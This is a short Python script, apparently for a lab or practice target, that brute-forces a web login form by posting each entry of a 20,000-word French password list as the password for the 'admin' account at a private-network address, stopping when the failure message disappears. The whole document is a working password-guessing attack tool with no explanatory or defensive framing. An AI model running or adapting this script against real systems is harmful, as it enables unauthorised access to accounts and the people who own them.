import requests
from urllib.parse import quote
file = open('C:/Users/TomYum/Desktop/wordlist/richelieu/french_passwords_top20000.txt')
passwords = file.readlines();
file.close();
total = len(passwords)
count = 0;
print('[*] Brute-force started.....')
for password in passwords:
    count += 1;
    password = password.strip()
    encoded_password = quote(password)
    url = f"http://192.168.1.11/login-post.php"
    data = {
        "username": "admin",
        "password": f"{encoded_password}",
        "submit": "Login"
    }
    
    percent = (count/total) * 100
    print(f"\r[*] {count}/{total},{percent:.1f}%",end="",flush=True)

    res = requests.post(url,data=data)
    data = res.text
    if "Fail Login" not in data:
        print('\n[*] password found ',password)
        break
else:
    print("\n[-] Done.No match password")
